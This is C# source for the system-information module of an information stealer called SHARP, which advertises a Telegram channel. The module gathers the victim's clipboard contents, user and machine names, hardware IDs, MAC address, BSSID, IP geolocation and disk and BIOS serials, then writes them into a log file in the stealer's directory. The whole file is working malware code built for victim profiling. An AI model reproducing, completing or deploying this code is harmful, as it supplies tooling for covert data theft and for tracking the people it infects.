using Microsoft.Win32;
using System;
using System.Drawing;
using System.IO;
using System.Management;
using System.Threading.Tasks;

namespace SHARP
{
    class SystemInfo
    {
        public static async Task GetSystem(string head) // Запись файла Information
        {
            string Stealer_Dir = head;
            string InfoText = (
                     "\n---░██████╗██╗░░██╗░█████╗░██████╗░██████╗░---" +
                     "\n---██╔════╝██║░░██║██╔══██╗██╔══██╗██╔══██╗---" +
                     "\n---╚█████╗░███████║███████║██████╔╝██████╔╝---" +
                     "\n---░╚═══██╗██╔══██║██╔══██║██╔══██╗██╔═══╝░---" +
                     "\n---██████╔╝██║░░██║██║░░██║██║░░██║██║░░░░░---" +
                     "\n---╚═════╝░╚═╝░░╚═╝╚═╝░░╚═╝╚═╝░░╚═╝╚═╝░░░░░---" +
                     "\n---------------t.me/CoderSharp----------------" +
                     "\n==============================================" +
                     "\n Operating system: " + GetSystemVersion() +
                     "\n PC user: " + compname + "/" + username +
                     "\n ClipBoard: " + Buffers.GetBuffer() +
                     "\n Launch: " + Help.ExploitName +
                     "\n==============================================" +
                     "\n Screen resolution: " + ScreenMetrics() +
                     "\n Current time: " + DateTime.Now +
                     "\n HWID: " + GetProcessorID() +
                     "\n==============================================" +
                     "\n CPU: " + GetCPUName() +
                     "\n RAM: " + GetRAM() +
                     "\n GPU: " + GetGpuName() +
                     "\n==============================================" +
                     "\n IP Geolocation: " + Help.IP + " " + Counting.country +
                     "\n Log Date: " + Help.date +
                     "\n BSSID: " + BSSID.GetBSSID() +
                     "\n==============================================" + 
                     "\n HDD: " + GetHDDSerialNo() + 
                     "\n MAC: " + GetMACAddress() +
                     "\n BIOS caption: " + GetBIOScaption() +
                     "\n==============================================");
            File.WriteAllText(Stealer_Dir + "\\Information.txt", InfoText);
        }

  
        public static string username = Environment.UserName;

        public static string compname = Environment.MachineName;

        public static string GetSystemVersion() 
        {
            return GetWindowsVersionName() + " " + GetBitVersion();
        }
        private static string GetMACAddress()
        {
            ManagementObjectCollection instances = new ManagementClass("Win32_NetworkAdapterConfiguration").GetInstances();
            string text = string.Empty;
            foreach (ManagementBaseObject managementBaseObject in instances)
            {
                ManagementObject managementObject = (ManagementObject)managementBaseObject;
                if (text == string.Empty && (bool)managementObject["IPEnabled"])
                {
                    text = managementObject["MacAddress"].ToString();
                }
                managementObject.Dispose();
            }
            return text;
        }


        public static string ScreenMetrics() // Получение разрешение экрана
        {
            Rectangle bounds = System.Windows.Forms.Screen.GetBounds(Point.Empty);
            int width = bounds.Width;
            int height = bounds.Height;
            return width + "x" + height;
        }

        private static string GetBIOScaption()
        {
            foreach (ManagementBaseObject managementBaseObject in new ManagementObjectSearcher("root\\CIMV2", "SELECT * FROM Win32_BIOS").Get())
            {
                ManagementObject managementObject = (ManagementObject)managementBaseObject;
                try
                {
                    return managementObject.GetPropertyValue("Caption").ToString();
                }
                catch
                {
                }
            }
            return "BIOS Caption: Unknown";
        }

        public static string GetWindowsVersionName()
        {
            string sData = "Unknown System";
            try
            {
                using (ManagementObjectSearcher mSearcher = new ManagementObjectSearcher(@"root\CIMV2", " SELECT * FROM win32_operatingsystem"))
                {
                    foreach (ManagementObject tObj in mSearcher.Get())
                        sData = Convert.ToString(tObj["Name"]);
                    sData = sData.Split(new char[] { '|' })[0];
                    int iLen = sData.Split(new char[] { ' ' })[0].Length;
                    sData = sData.Substring(iLen).TrimStart().TrimEnd();
                }
            }
            catch (Exception e)
            {
                Console.WriteLine(e);
            }
            return sData;
        }
        private static string GetHDDSerialNo()
        {
            ManagementObjectCollection instances = new ManagementClass("Win32_LogicalDisk").GetInstances();
            string text = "";
            foreach (ManagementBaseObject managementBaseObject in instances)
            {
                ManagementObject managementObject = (ManagementObject)managementBaseObject;
                text += Convert.ToString(managementObject["VolumeSerialNumber"]);
            }
            return text;
        }

        private static string GetBitVersion() 
        {
            try
            {
                if (Registry.LocalMachine.OpenSubKey(@"HARDWARE\Description\System\CentralProcessor\0")
                    .GetValue("Identifier")
                    .ToString()
                    .Contains("x86"))
                    return "(32 Bit)";
                else
                    return "(64 Bit)";
            }
            catch (Exception e)
            {
                Console.WriteLine(e);
            }
            return "(Unknown)";
        }
        

        public static string GetCPUName() 
        {
            try
            {
                string CPU = string.Empty;
                ManagementObjectSearcher mSearcher = new ManagementObjectSearcher("root\\CIMV2", "SELECT * FROM Win32_Processor");
                foreach (ManagementObject mObject in mSearcher.Get())
                {
                    CPU = mObject["Name"].ToString();
                }
                return CPU;
            }
            catch (Exception e)
            {
                Console.WriteLine(e + "СистемИнфа");
                return "Error";
            }
        }

        public static string GetRAM()
        {
            try
            {
                int RamAmount = 0;
                using (ManagementObjectSearcher MOS = new ManagementObjectSearcher("Select * From Win32_ComputerSystem"))
                {
                    foreach (ManagementObject MO in MOS.Get())
                    {
                        double Bytes = Convert.ToDouble(MO["TotalPhysicalMemory"]);
                        RamAmount = (int)(Bytes / 1048576) - 1;
                        break;
                    }
                }
                return RamAmount.ToString() + "MB";
            }
            catch (Exception e)
            {
                Console.WriteLine(e);
                return "Error";
            }
        }
        public static string GetProcessorID()
        {
            string sProcessorID = string.Empty;
            ManagementObjectSearcher oManagementObjectSearcher = new ManagementObjectSearcher("SELECT ProcessorId FROM Win32_Processor");
            ManagementObjectCollection oCollection = oManagementObjectSearcher.Get();
            foreach (ManagementObject oManagementObject in oCollection)
            {
                sProcessorID = (string)oManagementObject["ProcessorId"];
            }
            return (sProcessorID);
        }
        public static string GetGpuName() 
        {
            try
            {
                ManagementObjectSearcher mSearcher = new ManagementObjectSearcher("root\\CIMV2", "SELECT * FROM Win32_VideoController");
                foreach (ManagementObject mObject in mSearcher.Get())
                    return mObject["Name"].ToString();
            }
            catch (Exception e)
            {
                Console.WriteLine(e);
            }
            return "Unknown";
        }
    }
}
